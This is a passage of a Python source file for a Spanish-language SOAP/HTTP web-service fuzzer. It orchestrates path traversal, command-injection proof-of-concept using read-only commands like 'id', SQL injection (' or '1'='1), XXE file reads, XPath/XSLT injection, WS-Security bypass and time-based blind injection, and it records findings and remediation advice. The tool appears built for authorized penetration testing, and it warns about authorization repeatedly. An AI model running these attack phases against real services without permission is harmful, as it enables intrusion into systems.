            control = send(get_session(proxy), trav_method, ctrl_url, req.headers,
                           req.body, req.verify_tls, timeout, "traversal-control",
                           payload=ctrl_payload, keep_body=True)
            cseq0 = seqn("trav-control", control, "info")
            print(C.gray(f"  [#{cseq0:05d}] Control de ruta inexistente: "
                         f"status {control.status} ({control.length} bytes)"))
            launched += 1

            def trav_worker(item):
                payload, turl = item
                return send(get_session(proxy), trav_method, turl, req.headers,
                            req.body, req.verify_tls, timeout, "traversal",
                            payload=payload, keep_body=True)

            prog_cb = (lambda d, t: progress.update(d, t, "traversal ")) if progress else None
            results = execute_concurrent(trav_urls, trav_worker, threads, interval_s,
                                         on_done=prog_cb, key_fn=lambda it: it[0])
            if progress:
                progress.done()
            launched += len(trav_urls)
            phase_sent["traversal"] = len(trav_urls)

            sin_anomalia = 0
            for (payload, _turl), res in zip(trav_urls, results):
                level, notes, why, fix = classify_traversal(baseline, res, control=control)
                if level in ("critical", "high", "medium", "low"):
                    bump(level)
                tseq = seqn("traversal", res, level)   # siempre al log
                if level in ("critical", "high", "medium", "low"):
                    rec_finding(tseq, "traversal", level, res, "; ".join(notes),
                                why, fix)
                # En terminal solo se muestran hallazgos CRÍTICA/ALTO/MEDIO.
                # Los 'info' (sin anomalía) y los BAJA quedan solo en el log.
                if level in ("info", "low") and not show_low:
                    if level == "info":
                        sin_anomalia += 1
                    continue
                status_s = str(res.status) if res.status else "ERR"
                print(f"  #{tseq:05d} {tag(level)} {status_s:4} payload: {payload}")
                for nt in notes:
                    print(C.gray(f"             > {nt}"))
                if level in ("critical", "high", "medium"):
                    show_finding(why, fix)
            if sin_anomalia and not show_low:
                print(C.gray(f"  ({sin_anomalia} payload(s) sin anomalía — "
                             f"detalle en el log)"))

    # ---- PoC de inyección de comandos (opcional, confirma explotabilidad) ----
    if do_cmdi:
        cmds = cmdi_commands or list(CMDI_COMMANDS.keys())
        print(C.bold("\n=== PoC inyección de comandos (demostración de RCE) ==="))
        print(C.yellow("  [!] Fase ACTIVA: inyecta comandos de lectura ("
                       + ", ".join(cmds) + ") para demostrar explotabilidad."))
        print(C.yellow("      Úsala solo con autorización explícita. Lee el body de la "
                       "respuesta para confirmar la ejecución."))
        cases = build_cmdi_injections(req, cmds)
        if not cases:
            print(C.gray("  No se hallaron puntos de inyección (query/body) en la petición."))
        else:
            def cmdi_worker(case):
                return send(get_session(proxy), case["method"], case["url"],
                            req.headers, case["body"], req.verify_tls, timeout,
                            "cmdi", payload=f"{case['desc']} -> {case['cmd']}",
                            keep_body=True)

            prog_cb = (lambda d, t: progress.update(d, t, "cmdi ")) if progress else None
            results = execute_concurrent(cases, cmdi_worker, threads, interval_s,
                                         on_done=prog_cb,
                                         key_fn=lambda c: f"{c['desc']}|{c['cmd']}|{c['url']}")
            if progress:
                progress.done()
            launched += len(cases)
            phase_sent["cmdi"] = len(cases)

            confirmados = 0
            for case, res in zip(cases, results):
                level, notes, why, fix = classify_cmdi(res, res.body_text, case["cmd"])
                cseq = seqn("cmdi", res, level)
                if level == "critical":
                    confirmados += 1
                    bump("critical")
                    evid = _extract_evidence(res.body_text, case["cmd"])
                    rec_finding(cseq, "cmdi", level, res, "; ".join(notes),
                                why, fix, evidence=evid)
                    status_s = str(res.status) if res.status else "ERR"
                    print(f"  #{cseq:05d} {tag(level)} {status_s:4} "
                          f"[{case['cmd']}] {case['desc']}")
                    for nt in notes:
                        print(LEVEL_FMT["critical"](f"             > {nt}"))
                    if evid:
                        print(C.gray("             Evidencia: ") + evid)
                    show_finding(why, fix)
            if confirmados == 0:
                print(C.green(f"  Sin RCE confirmada en {len(cases)} inyecciones probadas."))
            else:
                print(C.red(C.bold(f"  >> {confirmados} inyección(es) con RCE CONFIRMADA "
                                   f"(CRÍTICA).")))

    # ---- Inyección en valores de etiquetas: SQLi + validación de tipo ----
    if do_tags:
        print(C.bold("\n=== Inyección en etiquetas (SQLi + validación de tipo) ==="))
        print(C.yellow("  [!] Fase ACTIVA: inyecta en los valores de las etiquetas del body. "
                       "Lee la respuesta para analizar. Úsala solo con autorización."))
        tag_cases = build_tag_injections(req, only_tags=tags_only,
                                         sqli_payloads=sqli_payloads,
                                         type_payloads=type_payloads)
        if not tag_cases:
            print(C.gray("  No se hallaron etiquetas con valor en el body (¿body no-XML?)."))
        else:
            n_tags = len({c["group"] for c in tag_cases})
            print(C.gray(f"  Etiquetas con valor: {n_tags} | "
                         f"payloads SQLi: {len(sqli_payloads or DEFAULT_SQLI_PAYLOADS)} | "
                         f"payloads tipo: {len(type_payloads or DEFAULT_TYPE_PAYLOADS)} | "
                         f"pruebas: {len(tag_cases)}"))

            def tag_worker(case):
                return send(get_session(proxy), case["method"], req.url, req.headers,
                            case["body"], req.verify_tls, timeout, "tags",
                            payload=f"<{case['tag']}> {case['kind']}={case['value']}",
                            keep_body=True)

            prog_cb = (lambda d, t: progress.update(d, t, "etiquetas ")) if progress else None
            results = execute_concurrent(
                tag_cases, tag_worker, threads, interval_s, on_done=prog_cb,
                key_fn=lambda c: f"{c['group']}|{c['pi']}|{c['kind']}")
            if progress:
                progress.done()
            launched += len(tag_cases)
            # Pruebas por categoría: SQLi = payloads por etiqueta (casos 'true');
            # validación de tipo = casos 'type'.
            phase_sent["sqli"] = sum(1 for c in tag_cases if c["kind"] == "sqli_true")
            phase_sent["typecheck"] = sum(1 for c in tag_cases if c["kind"] == "type")

            # Índice por (grupo, payload, kind) para emparejar verdadero/falso.
            res_by = {(c["group"], c["pi"], c["kind"]): r
                      for c, r in zip(tag_cases, results)}
            seen = set()
            typed_med = set()      # dedupe MEDIO (validación de tipo) por etiqueta
            typed_low = set()      # dedupe BAJO (error interno divulgado) por etiqueta
            hallados = 0
            for c in tag_cases:
                g, pi, tg = c["group"], c["pi"], c["tag"]
                # --- SQLi: una vez por (grupo, payload) desde su caso verdadero ---
                if c["kind"] == "sqli_true" and (g, pi, "sqli") not in seen:
                    seen.add((g, pi, "sqli"))
                    t_res = res_by.get((g, pi, "sqli_true"))
                    f_res = res_by.get((g, pi, "sqli_false"))  # puede ser None
                    level, notes, why, fix, evid = classify_sqli(
                        tg, c["value"], t_res, f_res, baseline)
                    if level in ("high", "medium"):
                        bump(level)
                        hallados += 1
                    sseq = seqn("sqli", t_res, level)
                    if level in ("high", "medium"):
                        rec_finding(sseq, "sqli", level, t_res, "; ".join(notes),
                                    why, fix, evidence=evid)
                        print(f"  #{sseq:05d} {tag(level)} <{tg}> SQLi "
                              f"(payload: {c['value']})")
                        for nt in notes:
                            print(LEVEL_FMT.get(level, str)(f"             > {nt}"))
                        if evid:
                            print(C.gray("             Evidencia: ") + evid)
                        show_finding(why, fix)
                # --- Caracteres especiales / validación de tipo (todos los campos) ---
                # Se registra cada prueba en el log; el HALLAZGO se reporta UNA vez
                # por etiqueta y por nivel (MEDIO validación / BAJO error interno).
                elif c["kind"] == "type":
                    r = res_by.get((g, pi, "type"))
                    level, notes, why, fix, evid = classify_type(
                        tg, r, baseline, c["original"], c["numeric"], c["value"])
                    tseq2 = seqn("typecheck", r, level)   # siempre al log
                    if level == "medium" and g not in typed_med:
                        typed_med.add(g)
                        bump(level); hallados += 1
                        rec_finding(tseq2, "typecheck", level, r, "; ".join(notes),
                                    why, fix, evidence=f"inyectó '{c['value'][:40]}'")
                        print(f"  #{tseq2:05d} {tag(level)} <{tg}> validación de tipo "
                              f"(inyectó '{c['value'][:40]}')")
                        for nt in notes:
                            print(LEVEL_FMT["medium"](f"             > {nt}"))
                        show_finding(why, fix)
                    elif level == "low" and g not in typed_low:
                        # BAJO (divulgación de error interno): al log/informe siempre;
                        # en terminal solo con --show-low (coherente con las BAJA).
                        typed_low.add(g)
                        bump(level); hallados += 1
                        rec_finding(tseq2, "typecheck", level, r, "; ".join(notes),
                                    why, fix, evidence=evid)
                        if show_low:
                            print(f"  #{tseq2:05d} {tag(level)} <{tg}> error interno "
                                  f"divulgado ({evid})")
                            for nt in notes:
                                print(LEVEL_FMT["low"](f"             > {nt}"))
                            show_finding(why, fix)
            if hallados == 0:
                print(C.green(f"  Sin SQLi, validación de tipo ni errores internos detectados."))
            else:
                print(C.red(C.bold(f"  >> {hallados} hallazgo(s) en etiquetas.")))

    # ======================================================================= #
    #  Fases específicas de gateway XML / middleware (DataPower, IIB, WAS)
    # ======================================================================= #
    AUTZ = ("  [!] Fase ACTIVA (PoC). Úsala solo con autorización explícita; "
            "envía peticiones manipuladas al servicio.")

    def _simple_phase(title, cases, classify_one, key_fn, prog_label, phase_name):
        """Ejecuta una fase 'caso -> clasificación' y reporta/registra hallazgos."""
        nonlocal launched
        print(C.bold(f"\n=== {title} ==="))
        print(C.yellow(AUTZ))
        if not cases:
            print(C.gray("  No aplicable a esta petición (sin punto de prueba válido)."))
            return
        print(C.gray(f"  Pruebas: {len(cases)}"))

        def worker(case):
            return send(get_session(proxy), case["method"], case["url"],
                        case.get("headers", req.headers), case["body"],
                        req.verify_tls, timeout, phase_name,
                        payload=case["desc"], keep_body=True)

        prog_cb = (lambda d, t: progress.update(d, t, prog_label)) if progress else None
        results = execute_concurrent(cases, worker, threads, interval_s,
                                     on_done=prog_cb, key_fn=key_fn)
        if progress:
            progress.done()
        launched += len(cases)
        phase_sent[phase_name] = phase_sent.get(phase_name, 0) + len(cases)
        hall = 0
        for case, res in zip(cases, results):
            level, notes, why, fix, evid = classify_one(res, case)
            sq = seqn(phase_name, res, level)
            if level in ("critical", "high", "medium", "low"):
                bump(level)
                hall += 1
                rec_finding(sq, phase_name, level, res, "; ".join(notes), why, fix,
                            evidence=str(evid))
                if level == "low" and not show_low:
                    continue
                status_s = str(res.status) if res.status else "ERR"
                print(f"  #{sq:05d} {tag(level)} {status_s:4} {case['desc']}")
                for nt in notes:
                    print(LEVEL_FMT.get(level, str)(f"             > {nt}"))
                if evid:
                    print(C.gray("             Evidencia: ") + str(evid))
                show_finding(why, fix)
        if hall == 0:
            print(C.green(f"  Sin hallazgos en {len(cases)} pruebas."))
        else:
            print(C.red(C.bold(f"  >> {hall} hallazgo(s).")))

    # ---- 1) XXE ----
    if do_xxe:
        _simple_phase("XXE — XML External Entity (PoC lectura de archivo)",
                      build_xxe_injections(req, only_tags=tags_only),
                      lambda res, case: classify_xxe(res, case),
                      lambda c: c["desc"], "xxe ", "xxe")

    # ---- 2) XPath injection (diferencial booleano + error) ----
    if do_xpath:
        print(C.bold("\n=== XPath / XQuery injection ==="))
        print(C.yellow(AUTZ))
        xp_cases = build_xpath_injections(req, only_tags=tags_only)
        if not xp_cases:
            print(C.gray("  No se hallaron etiquetas con valor en el body (¿body no-XML?)."))
        else:
            print(C.gray(f"  Pruebas: {len(xp_cases)}"))

            def xp_worker(case):
                return send(get_session(proxy), case["method"], req.url, req.headers,
                            case["body"], req.verify_tls, timeout, "xpath",
                            payload=f"<{case['tag']}> {case['kind']}={case['value']}",
                            keep_body=True)
            prog_cb = (lambda d, t: progress.update(d, t, "xpath ")) if progress else None
            xp_results = execute_concurrent(
                xp_cases, xp_worker, threads, interval_s, on_done=prog_cb,
                key_fn=lambda c: f"{c['group']}|{c['pi']}|{c['kind']}")
            if progress:
                progress.done()
            launched += len(xp_cases)
            # Pruebas XPath = pares verdadero/falso + error por etiqueta.
            phase_sent["xpath"] = len({(c["group"], c["pi"]) for c in xp_cases})
            xp_by = {(c["group"], c["pi"], c["kind"]): r for c, r in zip(xp_cases, xp_results)}
            seen_xp = set()
            hall = 0
            for c in xp_cases:
                g, pi, tg = c["group"], c["pi"], c["tag"]
                if c["kind"] in ("xp_true", "xp_err") and (g, pi) not in seen_xp:
                    seen_xp.add((g, pi))
                    t_res = xp_by.get((g, pi, c["kind"]))
                    f_res = xp_by.get((g, pi, "xp_false"))
                    level, notes, why, fix, evid = classify_xpath(tg, t_res, f_res, baseline)
                    xseq = seqn("xpath", t_res, level)
                    if level in ("high", "medium"):
                        bump(level); hall += 1
                        rec_finding(xseq, "xpath", level, t_res, "; ".join(notes),
                                    why, fix, evidence=str(evid))
                        print(f"  #{xseq:05d} {tag(level)} <{tg}> XPath (payload: {c['value']})")
                        for nt in notes:
                            print(LEVEL_FMT.get(level, str)(f"             > {nt}"))
                        if evid:
                            print(C.gray("             Evidencia: ") + str(evid))
                        show_finding(why, fix)
            if hall == 0:
                print(C.green(f"  Sin XPath injection detectada en {len(xp_cases)} pruebas."))
            else:
                print(C.red(C.bold(f"  >> {hall} hallazgo(s) de XPath.")))

    # ---- 3) SOAPAction spoofing + Content-Type confusion ----
    if do_proto:
        _simple_phase("SOAPAction spoofing + Content-Type confusion",
                      build_protocol_cases(req),
                      lambda res, case: classify_protocol(res, baseline, case),
                      lambda c: c["desc"], "proto ", "protocol")

    # ---- 4) Manipulación estructural / validación XSD ----
    if do_struct:
        _simple_phase("Manipulación estructural / validación XSD",
                      build_structural_cases(req),
                      lambda res, case: classify_structural(res, baseline, case),
                      lambda c: c["desc"], "estruct ", "structural")

    # ---- 5) WS-Security (enforcement) ----
    if do_wssec:
        wss = build_wssec_cases(req)
        if not wss and not _has_wssecurity(req.body.decode("utf-8", "replace") if req.body else ""):
            print(C.bold("\n=== WS-Security (enforcement) ==="))
            print(C.gray("  La petición no incluye WS-Security; nada que probar."))
        else:
            _simple_phase("WS-Security (enforcement)", wss,
                          lambda res, case: classify_wssec(res, baseline, case),
                          lambda c: c["desc"], "wssec ", "wssec")

    # ---- 6a) XSLT injection ----
    if do_xslt:
        _simple_phase("XSLT injection", build_xslt_injections(req, only_tags=tags_only),
                      lambda res, case: classify_xslt(case["tag"], res),
                      lambda c: f"{c['tag']}|{c['pi']}", "xslt ", "xslt")

    # ---- 6b) Inyección ciega basada en tiempo (medición secuencial y pareada) ----
    if do_timebased:
        print(C.bold("\n=== Inyección ciega basada en tiempo (SQLi/cmdi) ==="))
        print(C.yellow(AUTZ))
        tb_cases = build_timebased_cases(req, time_delay, only_tags=tags_only)
        if not tb_cases:
            print(C.gray("  No se hallaron puntos de inyección en el body."))
        else:
            thr = max(0.0, time_delay * 1000 * 0.6)   # umbral de confirmación (ms)
            print(C.gray(f"  Pruebas: {len(tb_cases)} | retardo: {time_delay}s | "
                         f"umbral: {int(thr)} ms (medición secuencial)"))
            seen_tb = set()
            hall = 0
            for c in tb_cases:
                k = (c["tag"], c["engine"])
                if k in seen_tb:
                    continue
                seen_tb.add(k)
                # Control (sin retardo) y payload con retardo, al mismo punto.
                r_ctrl = send(get_session(proxy), c["method"], c["url"], req.headers,
                              c["body_ctrl"], req.verify_tls, timeout + time_delay + 5,
                              "timebased", payload=f"<{c['tag']}> {c['engine']} control", keep_body=True)
                r_slp = send(get_session(proxy), c["method"], c["url"], req.headers,
                             c["body"], req.verify_tls, timeout + time_delay + 5,
                             "timebased", payload=f"<{c['tag']}> {c['engine']} sleep", keep_body=True)
                launched += 2
                phase_sent["timebased"] = phase_sent.get("timebased", 0) + 1
                if r_slp.error or r_ctrl.error:
                    seqn("timebased", r_slp if r_slp.error else r_ctrl, "info")
                    continue
                delta = (r_slp.elapsed_ms or 0) - (r_ctrl.elapsed_ms or 0)
                confirmed = (r_slp.elapsed_ms or 0) >= thr and delta >= thr
                level = "high" if confirmed else "info"
                tseq = seqn("timebased", r_slp, level)
                if confirmed:
                    bump("high"); hall += 1
                    notes = [f"Inyección ciega por TIEMPO confirmada en <{c['tag']}> ({c['engine']}): "
                             f"control {r_ctrl.elapsed_ms} ms vs sleep {r_slp.elapsed_ms} ms "
                             f"(delta {delta} ms, retardo pedido {time_delay}s)."]
                    why = (f"El payload de retardo inyectado en <{c['tag']}> hizo que la respuesta "
                           f"tardara ~{time_delay}s más que el control sin retardo (delta {delta} ms). "
                           f"La latencia controlada por el atacante confirma inyección a ciegas "
                           f"({c['engine']}) aunque no haya salida en la respuesta.")
                    rec_finding(tseq, "timebased", "high", r_slp, "; ".join(notes), why,
                                FIX_TIMEBASED, evidence=f"delta {delta} ms")
                    print(f"  #{tseq:05d} {tag('high')} <{c['tag']}> {c['engine']} "
                          f"(control {r_ctrl.elapsed_ms} ms -> sleep {r_slp.elapsed_ms} ms)")
                    show_finding(why, FIX_TIMEBASED)
            if hall == 0:
                print(C.green("  Sin inyección basada en tiempo confirmada."))
            else:
                print(C.red(C.bold(f"  >> {hall} inyección(es) a ciegas CONFIRMADA(s).")))

    # ---- Resumen de este microservicio ----
    print(C.bold(f"\n=== Resumen: {target_name} ==="))
    print(f"  Hallazgos CRÍTICA: {C.red(C.bold(str(summary_counts['critical'])))}")
    print(f"  Hallazgos ALTO   : {C.orange(str(summary_counts['high']))}")
    print(f"  Hallazgos MEDIO  : {C.yellow(str(summary_counts['medium']))}")
    print(f"  Hallazgos BAJO   : {C.green(str(summary_counts['low']))} "
          + C.gray("(no impresos; en log/informe)"))
    print(f"  Payloads lanzados: {launched}")

    # Resumen de pruebas por tipo: cuántas se enviaron y cuántas fueron efectivas.
    tsum = build_test_summary(phase_sent, findings)
    if tsum:
        print(C.bold("\n  Resumen de pruebas realizadas:"))
        for name, sent, eff in tsum:
            linea = f"    - {name}: {sent} pruebas probadas, {eff} efectivas"
            print(C.red(linea) if eff else C.green(linea))
    print()

    return {"target": target_name, "counts": summary_counts, "launched": launched,
            "url": req.url, "findings": findings, "phase_sent": phase_sent}


def read_curl_input(args) -> str:
    if args.curl:
        return args.curl
    if args.curl_file:
        try:
            with open(args.curl_file, "r", encoding="utf-8") as f:
                return f.read()
        except OSError as e:
            sys.exit(f"[!] No se pudo leer '{args.curl_file}': {e}")
    if args.stdin:
        return sys.stdin.read()
    sys.exit("[!] Indica el curl con --curl, --curl-file o --stdin.")


def _build_var_dict(pairs: Optional[List[str]]) -> Dict[str, str]:
    out: Dict[str, str] = {}
    for p in pairs or []:
        if "=" in p:
            k, v = p.split("=", 1)
            out[k.strip()] = v
    return out


def main():
    ap = argparse.ArgumentParser(
        description="Fuzzer de métodos y path traversal para microservicios SOAP/HTTP "
                    "(análisis por cabeceras y status).\n"
                    "Sin argumentos de entrada abre un menú interactivo.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    src = ap.add_argument_group("entrada (si se omite todo, se abre el menú)")
    src.add_argument("--curl", help="Comando curl entre comillas.")
    src.add_argument("--curl-file", help="Archivo con el comando curl.")
    src.add_argument("--stdin", action="store_true", help="Leer el curl desde stdin.")
    src.add_argument("--postman", help="Ruta de una colección Postman (.json).")
    src.add_argument("--select", default="all",
                     help="Qué peticiones de la colección usar: 'all', '1,3,5' o '2-6'.")
    src.add_argument("--var", action="append",
                     help="Variable de colección clave=valor (repetible). Ej: --var baseUrl=https://host")

    ap.add_argument("--methods", default=None,
                    help="Lista de métodos separados por coma. Por defecto: "
                         + ",".join(DEFAULT_METHODS))
    ap.add_argument("--methods-file",
                    help="Archivo .txt con un método por línea (ignora vacías y '#'). "
                         "Tiene prioridad sobre --methods.")
    ap.add_argument("--traversal-file",
                    help="Archivo .txt con un payload de path traversal por línea "
                         "(ignora vacías y '#'). Reemplaza la lista por defecto.")
    ap.add_argument("--timeout", type=float, default=15.0, help="Timeout por petición (s).")
    ap.add_argument("--threads", type=int, default=1,
                    help="Hilos concurrentes por lote (ej: 10). Por defecto 1 (secuencial).")
    ap.add_argument("--interval", type=float, default=0.0,
                    help="Milisegundos de espera entre lotes de hilos (ej: 500).")
    ap.add_argument("--delay", type=float, default=0.0,
                    help="(Compat.) Pausa en segundos entre peticiones cuando --threads=1.")
    ap.add_argument("--no-methods", action="store_true", help="Omitir el fuzzing de métodos.")
    ap.add_argument("--no-traversal", action="store_true", help="Omitir path traversal.")
    ap.add_argument("--cmdi", action="store_true",
                    help="Fase ACTIVA de PoC: inyecta comandos de lectura no destructivos "
                         "(id, ip a) para demostrar explotabilidad (RCE). Requiere "
                         "autorización explícita. Lee el body de la respuesta para confirmar.")
    ap.add_argument("--cmdi-cmd", action="append",
                    choices=list(CMDI_COMMANDS.keys()),
                    help="Qué comando(s) de prueba usar en la fase --cmdi (repetible). "
                         "Por defecto se prueban TODOS los comandos de lectura "
                         "disponibles; usa esta opción para limitar el set (p. ej. "
                         "--cmdi-cmd id --cmdi-cmd 'uname -a'). Solo comandos de lectura.")
    ap.add_argument("--tags", action="store_true",
                    help="Fase ACTIVA: inyecta en los valores de las etiquetas del body XML "
                         "para probar SQLi (' or '1'='1) y validación de tipo (letras/símbolos "
                         "en campos numéricos). Requiere autorización.")
    ap.add_argument("--tags-only",
                    help="Limitar la fase --tags a estas etiquetas (nombres separados por "
                         "coma, sin namespace). Por defecto: todas las que tengan valor.")
    ap.add_argument("--sqli-file",
                    help="Archivo .txt con payloads SQLi (uno por línea, ignora vacías y '#'). "
                         "Reemplaza la lista por defecto. Para cada payload se deriva su "
                         "contraparte falsa (p. ej. '1'='1 -> '1'='2) si es posible.")
    ap.add_argument("--type-file",
                    help="Archivo .txt con payloads de validación de tipo (letras/símbolos, "
                         "uno por línea). Reemplaza la lista por defecto para campos numéricos.")

    xmlg = ap.add_argument_group(
        "pruebas de gateway XML / middleware (DataPower, IIB/ACE, WAS) — fases ACTIVAS")
    xmlg.add_argument("--xxe", action="store_true",
                      help="XXE: inyecta DOCTYPE/entidad para leer un archivo del sistema "
                           "(PoC de lectura confirmada por contenido). ACTIVA POR DEFECTO; "
                           "este flag se mantiene por compatibilidad. Usa --no-xxe para omitirla.")
    xmlg.add_argument("--no-xxe", action="store_true",
                      help="Omitir la fase XXE (que corre por defecto).")
    xmlg.add_argument("--xpath", action="store_true",
                      help="XPath/XQuery injection: diferencial booleano verdadero/falso "
                           "y detección por error del motor XPath.")
    xmlg.add_argument("--proto", action="store_true",
                      help="SOAPAction spoofing y Content-Type confusion: comprueba si el "
                           "gateway valida SOAPAction y Content-Type.")
    xmlg.add_argument("--struct", action="store_true",
                      help="Manipulación estructural/XSD: quita obligatorios, duplica, "
                           "altera namespaces y añade elementos no declarados.")
    xmlg.add_argument("--wssec", action="store_true",
                      help="WS-Security: prueba si el servicio procesa mensajes sin "
                           "seguridad, con Timestamp caducado, credencial inválida o sin firma.")
    xmlg.add_argument("--xslt", action="store_true",
                      help="XSLT injection: inyecta funciones XSLT (system-property) y "
                           "detecta ejecución/errores del procesador.")
    xmlg.add_argument("--timebased", action="store_true",
                      help="Inyección ciega basada en TIEMPO (SQLi/cmdi): mide el retardo "
                           "inducido vs un control. Añade latencia; medición secuencial.")
    xmlg.add_argument("--time-delay", type=int, default=5,
                      help="Segundos de retardo para la fase --timebased (por defecto 5).")
    xmlg.add_argument("--xml-suite", action="store_true",
                      help="Atajo: activa --xxe --xpath --proto --struct --wssec --xslt "
                           "(no incluye --timebased por la latencia que añade).")

    ap.add_argument("--catalog",
                    help="Ruta a un vulns.json (diccionario del plugin de Burp) para "
                         "poblar las columnas 'Nombre' y 'estandar' del CSV con el nombre "
                         "y los estándares de cada hallazgo. Si se omite, se autodetecta "
                         "'vulns.json' en el directorio actual o junto al script; si no, se "
                         "usa el catálogo por defecto incorporado.")
    ap.add_argument("--no-color", action="store_true", help="Desactivar colores.")
    ap.add_argument("--show-low", action="store_true",
                    help="Imprimir también en terminal los hallazgos de severidad BAJA "
                         "(por defecto no se imprimen, pero sí quedan en el log y el informe).")
    ap.add_argument("--log", default=None,
                    help="Ruta del log de ejecución. Por defecto: "
                         "soap_fuzzer_YYYYmmdd_HHMMSS.log en el directorio actual.")
    ap.add_argument("--csv", default=None,
                    help="Ruta del informe CSV de hallazgos. Por defecto: junto al log, "
                         "con extensión .csv.")
    ap.add_argument("--json", default=None, dest="json_path",
                    help="Ruta del informe JSON (estadísticas + resumen + hallazgos). "
                         "Por defecto: junto al log, con extensión .json.")
    ap.add_argument("--no-report", action="store_true",
                    help="No generar los informes CSV/JSON.")
    ap.add_argument("--full-log", nargs="?", const="__auto__", default=None,
                    help="Registrar TODOS los request+response+severidad en un log (una línea por "
                         "petición). Sin clave: Base64 del JSON. Sin valor usa el nombre del "
                         "log con extensión .full.b64/.full.enc; o indica una ruta.")
    ap.add_argument("--full-log-key", default=None,
                    help="Contraseña para CIFRAR el full-log con AES-256-GCM (clave derivada "
                         "con PBKDF2) y luego Base64. Activa el full-log. Si se omite el valor "
                         "pero se pide cifrado en el menú, se pregunta sin eco.")
    ap.add_argument("--no-progress", action="store_true",
                    help="Desactivar la barra de progreso.")

    proxy_grp = ap.add_argument_group("proxy")
    proxy_grp.add_argument("--proxy-host", help="IP/host del proxy (ej: 127.0.0.1).")
    proxy_grp.add_argument("--proxy-port", type=int, help="Puerto del proxy (ej: 8080).")
    proxy_grp.add_argument("--proxy", help="Proxy HTTP(S) completo, ej: http://127.0.0.1:8080 "
                                           "(alternativa a --proxy-host/--proxy-port).")
    proxy_grp.add_argument("--burp", action="store_true",
                           help="Atajo: usa 127.0.0.1:8080 y desactiva verificación TLS "
                                "(necesario para HTTPS vía Burp salvo que confíes en su CA).")
    proxy_grp.add_argument("--proxy-timeout", type=float, default=5.0,
                           help="Timeout (s) de la validación de conectividad del proxy.")

    args = ap.parse_args()
    if args.no_color:
        C.enabled = False

    # --xml-suite: atajo que activa las fases XML/middleware (sin time-based).
    if getattr(args, "xml_suite", False):
        args.xxe = args.xpath = args.proto = args.struct = args.wssec = args.xslt = True

    # Catálogo de estándares para las columnas Nombre/estandar del CSV.
    catalog = dict(DEFAULT_CATALOG)
    _cat_path = args.catalog
    if not _cat_path:
        for _c in ("vulns.json",
                   os.path.join(os.path.dirname(os.path.abspath(__file__)), "vulns.json")):
            if os.path.isfile(_c):
                _cat_path = _c
                break
    if _cat_path:
        try:
            catalog.update(load_catalog(_cat_path))
            print(C.gray(f"[*] Catálogo de estándares: {os.path.abspath(_cat_path)}"))
        except Exception as e:
            print(C.yellow(f"[!] No se pudo leer el catálogo '{_cat_path}' "
                           f"({e}); se usa el catálogo por defecto."))

    has_input = any([args.curl, args.curl_file, args.stdin, args.postman])
    variables = _build_var_dict(args.var)

    # ---- Resolver proxy desde CLI: --proxy-host/--proxy-port o --proxy ----
    proxy = args.proxy
    if args.proxy_host or args.proxy_port is not None:
        host = args.proxy_host or "127.0.0.1"
        if args.proxy_port is None:
            fatal("Indicaste --proxy-host pero falta --proxy-port.")
        proxy = f"http://{host}:{args.proxy_port}"

    # ---- Reunir los objetivos (targets) ----
    targets: List[Tuple[str, ParsedRequest]] = []

    if not has_input:
        # Modo interactivo: menú
        targets, proxy = interactive_menu()
    elif args.postman:
        all_reqs = parse_postman(args.postman, variables=variables)
        targets = _select_targets(all_reqs, args.select)
    else:
        req = parse_curl(read_curl_input(args))
        targets = [("curl", req)]

    # ---- Proxy / TLS ----
    if args.burp:
        proxy = proxy or "http://127.0.0.1:8080"
        for _, pr in targets:
            pr.verify_tls = False

    # ---- Validación de conectividad del proxy ANTES de lanzar la prueba ----
    # Si hay proxy configurado y NO responde, se registra el error y se aborta.
    if proxy:
        check_proxy_connectivity(proxy, timeout=args.proxy_timeout)

    # Resolver variables aún pendientes y avisos de TLS
    for name, pr in targets:
        if variables:
            _apply_vars(pr, variables)
        pending = _unresolved_vars(pr)
        if pending:
            if sys.stdin.isatty():
                print(C.yellow(f"\n[!] '{name}' tiene variables sin resolver: {', '.join(pending)}"))
                resolved = {}
                for var in pending:
                    val = _prompt(f"    {var} = ")
                    if val:
                        resolved[var] = val
                _apply_vars(pr, resolved)
            else:
                print(C.yellow(f"[!] '{name}' tiene variables sin resolver "
                               f"({', '.join(pending)}). Usa --var clave=valor."))
        if proxy and pr.verify_tls:
            print(C.yellow("[!] Proxy activo con verificación TLS ON: los HTTPS pueden fallar "
                           "si el proxy no tiene CA de confianza. Usa --burp o -k."))

    interactive = (not has_input) and sys.stdin.isatty()

    # ---- Métodos: --methods-file > --methods > prompt (menú) > por defecto ----
    methods_file = args.methods_file
    if not methods_file and interactive and not args.methods:
        methods_file = _prompt(
            "\n  Archivo .txt de métodos (vacío = lista por defecto): ") or None
    if methods_file:
        methods = load_lines(methods_file, upper=True)
    elif args.methods:
        methods = [m.strip().upper() for m in args.methods.split(",") if m.strip()]
    else:
        methods = list(DEFAULT_METHODS)

    # ---- Payloads traversal: --traversal-file > prompt (menú) > por defecto ----
    traversal_file = args.traversal_file
    if not traversal_file and interactive and not args.no_traversal:
        traversal_file = _prompt(
            "  Archivo .txt de payloads traversal (vacío = lista por defecto): ") or None
    traversal_payloads = load_lines(traversal_file) if traversal_file else list(DEFAULT_TRAVERSAL_PAYLOADS)

    # ---- Dedupe: ningún método/payload se evalúa dos veces (preserva orden) ----
    def _dedup(seq: List[str]) -> List[str]:
        vistos, out = set(), []
        for x in seq:
            if x not in vistos:
                vistos.add(x)
                out.append(x)
        return out

    n_met_pre, n_pay_pre = len(methods), len(traversal_payloads)
    methods = _dedup(methods)
    traversal_payloads = _dedup(traversal_payloads)
    if len(methods) < n_met_pre or len(traversal_payloads) < n_pay_pre:
        print(C.gray(f"[*] Duplicados eliminados: "
                     f"{n_met_pre - len(methods)} método(s), "
                     f"{n_pay_pre - len(traversal_payloads)} payload(s)."))

    # ---- Concurrencia: prompt en el menú o flags CLI ----
    if interactive:
        t_in = _prompt(f"  Hilos concurrentes por lote [{args.threads}]: ", str(args.threads))
        try:
            args.threads = int(t_in)
        except ValueError:
            pass
        i_in = _prompt(f"  Intervalo entre lotes en ms [{int(args.interval)}]: ",
                       str(int(args.interval)))
        try:
            args.interval = float(i_in)
        except ValueError:
            pass
        if not args.cmdi:
            c_in = _prompt("  ¿PoC de inyección de comandos (id, ip a) para demostrar "
                           "RCE? Solo con autorización [s/N]: ", "n").lower()
            args.cmdi = c_in in ("s", "si", "sí", "y", "yes")
        if not args.tags:
            t_in = _prompt("  ¿Probar inyección en etiquetas (SQLi ' or '1'='1 + "
                           "validación de campos numéricos)? Solo con autorización [s/N]: ",
                           "n").lower()
